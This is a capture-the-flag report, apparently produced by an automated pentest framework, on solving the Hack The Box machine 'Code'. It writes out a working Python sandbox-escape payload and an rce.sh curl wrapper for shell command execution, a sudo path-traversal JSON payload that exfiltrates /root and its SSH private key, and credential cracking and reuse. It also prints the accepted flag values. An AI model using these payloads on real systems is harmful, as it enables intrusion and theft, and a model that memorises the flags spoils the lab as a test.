# Code (HTB machine 653)

- **Difficulty** 35 (Easy), Linux
- **Started** 2026-11-26T15:28:32Z, IP `10.129.231.240`
- **ArTeX task** 48
- **User flag** `c7bf35e43c8851cc0a5d9e4df8d59c54` — accepted
- **Root flag** `224d88a81c86a7d4fe8808de56d4073b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 151 blobs referencing `10.129.231.240`.
- ArTeX task `48`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Python sandbox escape / arbitrary command execution in /run_code (finding #95, `rce`)
  - **high** — backy.sh path traversal via sudo -> root file read (root flag) (finding #96, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.231.240:5000 (gunicorn/20.0.4, Flask, systemd unit app-production.service, app:app, 8 workers, user app-production). (finding #95)
- Endpoint: POST /run_code (form field code). (finding #95)
- Related endpoints: /register (open self-registration enables the precondition), /save_code, /load_code/<id> (the same interpreter persists code server-side). (finding #95)
- Code: /home/app-production/app/app.py, function run_code(). (finding #95)
- Precondition: a session cookie from any self-registered account; no other privilege needed. (finding #95)
- Host: 10.129.231.240 (HTB "Code", Ubuntu, OpenSSH 8.2p1). (finding #96)
- Asset: /usr/bin/backy.sh (bash wrapper, root-owned -rwxr-xr-x), invoked as sudo /usr/bin/backy.sh <task.json>; backend /usr/bin/backy (Go ELF, backy 1.2, root-owned -rwxr-xr-x, not stripped). (finding #96)
- Privilege granting the sink: sudoers rule (ALL : ALL) NOPASSWD: /usr/bin/backy.sh. (finding #96)
- Vulnerable parameter: directories_to_archive[] in the user-supplied JSON task file, plus destination (attacker-controlled output directory). (finding #96)
- Account required: any user with the sudo rule (here martin). (finding #96)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #95 (critical, `rce`) — Python sandbox escape / arbitrary command execution in /run_code**
- **Enumeration / affected scope:** (1) Asset: 10.129.231.240:5000 (gunicorn/20.0.4, Flask, systemd unit app-production.service, app:app, 8 workers, user app-production). (2) Endpoint: POST /run_code (form field code). (3) Related endpoints: /register (open self-registration enables the precondition), /save_code, /load_code/<id> (the same interpreter persists code server-side). (4) Code: /home/app-production/app/app.py, function run_code(). (5) Precondition: a session cookie from any self-registered account; no other privilege needed.
- **Attack path:** The Flask application on http://10.129.231.240:5000 executes user-supplied Python with exec() from POST /run_code and tries to sandbox it with a substring keyword blacklist. The blacklist is trivially defeated by building forbidden names at runtime (globals()["o"+"s"], getattr(o,"pop"+"en")), yielding arbitrary shell command execution as app-production (uid 1001) on the HTB "Code" host. It was used to read /home/app-production/user.txt.
- **Key reproduction steps:** (1) Register an account (open registration): curl -sS --noproxy '*' -i -c cj.txt -d 'username=pwn1&password=<redacted>' http://10.129.231.240:5000/register curl -sS --noproxy '*' -i -b cj.txt -c cj.txt -d 'username=pwn1&password=<redacted>' http://10.129.231.240:5000/login (2) Confirm the interpreter works: code=print("hi") → {"output":"hi\n"}. (3) Confirm the filter exists: code=print(open("/etc/passwd").read()) → {"output":"Use of restricted keywords is not allowed."}. (4) Confirm the filter is name-based only: code=print(globals()["__buil"+"tins__"]) → the full builtins dictionary is printed. (5) Execute a shell command with output capture (the flag read): curl -sS --noproxy '*' -b cj.txt \ http://10.129.231.240:5000/run_code (6) For repeat use, wrap it in a script (rce.sh CMD): #!/bin/bash # usage: ./rce.sh 'shell command' CMD="$1" CODE="o=globals()[\"o\"+\"s\"];p=getattr(o,\"pop\"+\"en\");print(''.join(list(p('''$CMD'''))) if True else '')" curl -sS --noproxy '*' -b cj.txt --data-urlencode "code=$CODE" http://10.129.231.240:5000/run_code Then ./rce.sh 'id; ls -la /home/app-production; sudo -n -l 2>&1'.
- **Outcome / measured impact:** Blacklist bypass: <redacted> of 5 payloads containing a literal blocked keyword were rejected (Use of restricted keywords is not allowed.); 10 of 10 payloads that assembled the name at runtime executed successfully and returned output — including os.popen, open, __import__("sqlite3"), and globals() builtins access. Command execution: id returned uid=1001(app-production) gid=1001(app-production) groups=1001(app-production); the same primitive ran ls, cat, ps aux, sudo -n -l, and cat /etc/crontab. Data extracted: 1 of 1 user flag (<hex omitted>); 3 of 3 rows of the user table (development, martin, pwn1) with MD5 digests; the complete /etc/passwd (37 accounts); the full app.py source; instance/database.db. Credential reuse: 1 of 2 real account hashes (martin) cracked against rockyou (14,344,391 entries) to a working password, which then authenticated over SSH — converting web RCE into an OS shell. Proof basis: executed live against the target; evidence is the recorded command/response pairs in the work trace (steps 21952, 21956, 21984, 21992, 21996, 22000, 22012, 22028, 22054, 22058).

**Finding #96 (high, `privilege-escalation`) — backy.sh path traversal via sudo -> root file read (root flag)**
- **Enumeration / affected scope:** (1) Host: 10.129.231.240 (HTB "Code", Ubuntu, OpenSSH 8.2p1). (2) Asset: /usr/bin/backy.sh (bash wrapper, root-owned -rwxr-xr-x), invoked as sudo /usr/bin/backy.sh <task.json>; backend /usr/bin/backy (Go ELF, backy 1.2, root-owned -rwxr-xr-x, not stripped). (3) Privilege granting the sink: sudoers rule (ALL : ALL) NOPASSWD: /usr/bin/backy.sh. (4) Vulnerable parameter: directories_to_archive[] in the user-supplied JSON task file, plus destination (attacker-controlled output directory). (5) Account required: any user with the sudo rule (here martin).
- **Attack path:** User martin may run /usr/bin/backy.sh as (ALL : ALL) NOPASSWD. The wrapper only strips a single non-recursive ../ occurrence from each directories_to_archive entry and then does a *string-prefix* check against /var/ and /home/. Supplying /home/....//....//root/ reduces to /home/../../root/ — still prefixed by /home/, so the check passes — and backy then tars /root as root, writing a world-readable archive into martin's directory. On HTB "Code" (10.129.231.240) this yielded /root/root.txt (the root flag) and /root/.ssh/id_rsa (root's private key).
- **Key reproduction steps:** (1) Confirm the sudo grant: $ id; sudo -l uid=1000(martin) gid=1000(martin) groups=1000(martin) User martin may run the following commands on localhost: (ALL : ALL) NOPASSWD: /usr/bin/backy.sh (2) Read the wrapper to find the validation logic: $ cat /usr/bin/backy.sh allowed_paths=("/var/" "/home/") updated_json=$(/usr/bin/jq '.directories_to_archive | = map(gsub("\\.\\./"; ""))' "$json_file") /usr/bin/echo "$updated_json" > "$json_file" directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]') is_allowed_path() { for allowed_path in "${allowed_paths[@]}"; do if [[ "$path" == $allowed_path* ]]; then return 0; fi; done; return 1; } for dir in $directories_to_archive; do if ! is_allowed_path "$dir"; then echo "Error: $dir is not allowed..."; exit 1; fi /usr/bin/backy "$json_file" (3) Write a task file whose directory resolves to /root after exactly one gsub("\\.\\./";"") pass, while still starting with /home/: {"destination": "/home/martin/backups/", "multiprocessing": false, "verbose_log": true, "directories_to_archive": ["/home/....//....//root/"], "exclude": []} (Encoding rationale: gsub("\\.\\./";"") is a *single* non-recursive substitution, so ....//....// → ../../.) (4) Run it as root: $ sudo /usr/bin/backy.sh /home/martin/backups/w1.json 2026/11/26 15:35:58 🍀 backy 1.2 2026/11/26 15:35:58 📋 Working with /home/martin/backups/w1.json ... 2026/11/26 15:35:58 💤 Nothing to sync 2026/11/26 15:35:58 📤 Archiving: [/home/../../root] 2026/11/26 15:35:58 📥 To: /home/martin/backups ... (5) Extract the flag (and the key) from the world-readable archive: $ mkdir -p /home/martin/xx && cd /home/martin/xx $ tar -xjf /home/martin/backups/code_home_.._.._root_2026_November.tar.bz2.part $ cat root/root.txt $ cat root/.ssh/id_rsa | head -3
- **Outcome / measured impact:** 1 of 1 traversal payloads tested escaped the allowed roots: /home/....//....//root/ → after one gsub pass /home/../../root/ → backy logged 📤 Archiving: [/home/../../root]. Resulting archive code_home_.._.._root_2026_November.tar.bz2.part (12895 bytes) contained the full /root tree; grep -E 'root.txt | .ssh | id_rsa' on the listing returned root/root.txt, root/.ssh/, root/.ssh/id_rsa, root/.ssh/authorized_keys. 2 of 2 root secrets extracted: root.txt = <hex omitted>, plus root's complete RSA private key. What the defense blocked: nothing for a correct ....// encoding. The check did reject a naive single-../ encoding (/home/....//root/ was normalized to /home/../root and only archived an essentially empty/46-byte tree) — so the *mechanism* is a normalization depth error, not an absent check. Proof basis: executed live against 10.129.231.240 over SSH as the real martin account.

### Privilege escalation

- **Finding #96 (high) — backy.sh path traversal via sudo -> root file read (root flag):** User martin may run /usr/bin/backy.sh as (ALL : ALL) NOPASSWD. The wrapper only strips a single non-recursive ../ occurrence from each directories_to_archive entry and then does a *string-prefix* check against /var/ and /home/. Supplying /home/....//....//root/ reduces to /home/../../root/ — still prefixed by /home/, so the check passes — and backy then tars /root as root, writing a world-readable archive into martin's directory. On HTB "Code" (10.129.231.240) this yielded /root/root.txt (the root flag) and /root/.ssh/id_rsa (root's private key).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 653).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=48` has status `done`, completed `2026-11-26T15:39:53.595692+00:00`.
- Findings recorded for this task: 2 (finding IDs #95, #96).

### Source references

- Queue entry: `notes/queue.json` (id 653, slug `code-653`, state `solved`, retired `true`).
- Task record: `data/tasks/48/` (16 files; task name `HTB Code (10.129.231.240)`).
- Local ARTEX task DB findings: #95, #96.
- Captured transcripts: `data/transcripts/conv-96.jsonl`, `data/transcripts/conv-97.jsonl`, `data/transcripts/exp48-planner.jsonl`, `data/transcripts/exp48-worker-i626.jsonl`, `data/transcripts/exp48-worker-i633.jsonl`, `data/transcripts/exp48-worker-i636.jsonl`, `data/transcripts/exp48-worker-i638.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 151 blobs referencing `10.129.231.240`.
- Historical ARTEX run log: `.work/logs/box-653.log` (main checkout).
